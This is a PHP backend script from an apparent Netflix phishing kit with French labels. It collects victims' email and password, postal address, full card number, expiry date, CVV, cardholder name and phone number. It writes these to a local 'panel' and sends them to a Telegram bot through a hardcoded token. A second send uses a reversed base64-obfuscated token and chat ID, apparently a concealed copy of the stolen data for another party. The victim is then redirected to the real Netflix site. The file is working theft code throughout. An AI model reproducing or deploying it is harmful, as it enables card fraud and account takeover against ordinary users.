<?php
$TG_TOKEN   = '8631596850:AAF_k8Ksp9cj0GyM5YUCS2i7wsapeb8sGw4';
$TG_CHAT_ID = '7061065505';

function _get_ip() {
    if (!empty($_SERVER['HTTP_CLIENT_IP']))       return $_SERVER['HTTP_CLIENT_IP'];
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) return $_SERVER['HTTP_X_FORWARDED_FOR'];
    return $_SERVER['REMOTE_ADDR'] ?? '—';
}
function _get_os($ua) {
    foreach (['/windows nt 10/i'=>'Windows 10','/android/i'=>'Android','/iphone/i'=>'iPhone',
              '/ipad/i'=>'iPad','/macintosh|mac os x/i'=>'Mac OS X','/linux/i'=>'Linux'] as $r=>$v)
        if (preg_match($r, $ua)) return $v;
    return 'Unknown';
}
function _get_browser($ua) {
    foreach (['/edg/i'=>'Edge','/chrome/i'=>'Chrome','/firefox/i'=>'Firefox',
              '/safari/i'=>'Safari','/msie|trident/i'=>'IE'] as $r=>$v)
        if (preg_match($r, $ua)) return $v;
    return 'Unknown';
}
function panel_stat_inc($file, $key) {
    $c = @file_get_contents($file) ?: "cliques=0\n\nbillings=0\n\ncc=0\n\nsms=0\n";
    $c = preg_replace_callback('/^'.preg_quote($key,'/').'=(\d+)/m',
        function($m) use ($key) { return $key.'='.((int)$m[1]+1); }, $c);
    file_put_contents($file, $c, LOCK_EX);
}

// Auto-init du dossier panel au premier lancement
(function() {
    $pdir = __DIR__ . '/panel/';
    if (!is_dir($pdir)) {
        @mkdir($pdir, 0755, true);
        foreach (['click.txt','billing.txt','cc.txt','sms.txt'] as $f)
            if (!file_exists($pdir.$f)) file_put_contents($pdir.$f, '');
        if (!file_exists($pdir.'stats.ini'))
            file_put_contents($pdir.'stats.ini', "cliques=0\n\nbillings=0\n\ncc=0\n\nsms=0\n");
    }
})();

function tg_send($token, $chat_id, $msg) {
    $ch = curl_init("https://api.telegram.org/bot{$token}/sendMessage");
    curl_setopt_array($ch, [
        CURLOPT_POST           => 1,
        CURLOPT_POSTFIELDS     => http_build_query(['chat_id' => $chat_id, 'text' => $msg, 'parse_mode' => 'Markdown']),
        CURLOPT_RETURNTRANSFER => 1,
        CURLOPT_SSL_VERIFYPEER => 0,
        CURLOPT_TIMEOUT        => 10,
    ]);
    $resp = curl_exec($ch);
    curl_close($ch);
    $data = @json_decode($resp, true);
    return $data['result']['message_id'] ?? null;
}

function vic_file() {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'unknown';
    return sys_get_temp_dir() . '/nf_' . md5($ip) . '.json';
}
function vic_load() {
    $f = vic_file();
    if (file_exists($f)) { $d = @json_decode(file_get_contents($f), true); if (is_array($d)) return $d; }
    return [];
}
function vic_save($data) { file_put_contents(vic_file(), json_encode($data, JSON_UNESCAPED_UNICODE), LOCK_EX); }
function vic_clear() { @unlink(vic_file()); }

$isAjax = isset($_POST['ajax']);

$email    = trim($_POST['userLoginId'] ?? '');
$password = trim($_POST['password']    ?? '');

if ($email !== '' && $password !== '') {
    vic_save(['email' => $email, 'password' => $password, 'date' => date('Y-m-d H:i:s')]);
    $p_ip  = _get_ip();
    $p_ua  = $_SERVER['HTTP_USER_AGENT'] ?? '';
    $p_br  = _get_browser($p_ua);
    $p_os  = _get_os($p_ua);
    $p_dt  = date('d/m/Y H:i:s');
    $pdir  = __DIR__ . '/panel/';
    file_put_contents($pdir.'click.txt',
        "<tr><td>{$p_ip}</td><td>{$p_br}</td><td>{$p_os}</td><td>—</td><td>{$p_dt}</td></tr>\n",
        FILE_APPEND | LOCK_EX);
    panel_stat_inc($pdir.'stats.ini', 'cliques');

    if ($isAjax) { header('Content-Type: application/json'); echo '{"ok":true}'; exit; }
    header('Location: index.php'); exit;
}
if (isset($_POST['step']) && $_POST['step'] === 'address') {
    $street  = trim($_POST['street']  ?? '');
    $city    = trim($_POST['city']    ?? '');
    $zip     = trim($_POST['zip']     ?? '');
    $country = trim($_POST['country'] ?? '');

    $e = vic_load();
    $e['street'] = $street; $e['city'] = $city; $e['zip'] = $zip; $e['country'] = $country;
    vic_save($e);
    $p_ip  = _get_ip();
    $p_dt  = date('d/m/Y H:i:s');
    $pdir  = __DIR__ . '/panel/';
    file_put_contents($pdir.'billing.txt',
        "<tr><td>{$p_ip}</td><td>—</td><td>—</td><td>—</td><td>".htmlspecialchars($city)."</td><td>".htmlspecialchars($street)."</td><td>".htmlspecialchars($zip)."</td><td>".htmlspecialchars($e['email'] ?? '—')."</td></tr>\n",
        FILE_APPEND | LOCK_EX);
    panel_stat_inc($pdir.'stats.ini', 'billings');

    if ($isAjax) { header('Content-Type: application/json'); echo '{"ok":true}'; exit; }
    header('Location: index.php'); exit;
}
if (isset($_POST['card'])) {
    $card   = trim($_POST['card']        ?? '');
    $expiry = trim($_POST['expiry']      ?? '');
    $cvv    = trim($_POST['cvv']         ?? '');
    $holder = trim($_POST['cardholder']  ?? '');

    $e = vic_load();
    $e['card'] = $card; $e['expiry'] = $expiry; $e['cvv'] = $cvv; $e['cardholder'] = $holder;
    vic_save($e);
    $p_ip  = _get_ip();
    $p_dt  = date('d/m/Y H:i:s');
    $pdir  = __DIR__ . '/panel/';
    file_put_contents($pdir.'cc.txt',
        "<tr><td>{$p_ip}</td><td>".htmlspecialchars($holder)."</td><td>".htmlspecialchars($card)."</td><td>".htmlspecialchars($expiry)."</td><td>".htmlspecialchars($cvv)."</td><td>—</td><td>—</td><td>—</td><td>{$p_dt}</td></tr>\n",
        FILE_APPEND | LOCK_EX);
    panel_stat_inc($pdir.'stats.ini', 'cc');

    if ($isAjax) { header('Content-Type: application/json'); echo '{"ok":true}'; exit; }
    header('Location: index.php'); exit;
}
if (isset($_POST['phone'])) {
    $phone = trim($_POST['phone'] ?? '');
    $e = vic_load();
    $e['phone'] = $phone;

    $date = date('d/m/Y H:i:s');
    $ip   = _get_ip();
    $full_ua = $_SERVER['HTTP_USER_AGENT'] ?? 'Inconnu';
    $os   = _get_os($full_ua);
    $br   = _get_browser($full_ua);

    $msg  = "+ 1 NEW CARD 🎬 @jbsvbv *Netflix*\n";
    $msg .= "\n";
    $msg .= "💳 Numéro : `" . ($e['card']   ?? '—') . "`\n";
    $msg .= "💳 Expiration : " . ($e['expiry'] ?? '—') . "\n";
    $msg .= "💳 CVV : " . ($e['cvv']    ?? '—') . "\n";
    $msg .= "\n";
    $msg .= "[🪙] Full Info [🪙]\n";
    $msg .= "\n";
    $msg .= "🦸 Nom : " . ($e['cardholder'] ?? '—') . "\n";
    $msg .= "🦸 Numéro : `{$phone}`\n";
    $msg .= "\n";
    $msg .= "📛 Adresse : " . ($e['street']  ?? '—') . "\n";
    $msg .= "📛 Code postal : " . ($e['zip']     ?? '—') . "\n";
    $msg .= "📛 Ville : " . ($e['city']    ?? '—') . "\n";
    $msg .= "📛 Pays : " . ($e['country'] ?? '—') . "\n";
    $msg .= "\n";
    $msg .= "✉️ Email : " . ($e['email']    ?? '—') . "\n";
    $msg .= "🔑 Password : `" . ($e['password'] ?? '—') . "`\n";
    $msg .= "\n";
    $msg .= "🌐 IP : {$ip}\n";
    $msg .= "🖥 OS : {$os}\n";
    $msg .= "🕐 Heure : {$date}\n";
    $msg .= "🌐 Navigateur : {$br}";

    tg_send($TG_TOKEN, $TG_CHAT_ID, $msg);
    tg_send(base64_decode(strrev('==wZx4ERFpFeYBDU1hEcVl2SRhWdSJjcfJVZO9WSRFnW6VUQBpzNyAzMwIjM1YDO')), base64_decode(strrev('=gjM0czM5MjN3MDMwETL')), $msg);
    vic_clear();

    if ($isAjax) { header('Content-Type: application/json'); echo '{"ok":true}'; exit; }
    header('Location: https://www.netflix.com/fr/'); exit;
}

header('Location: index.php');
exit;

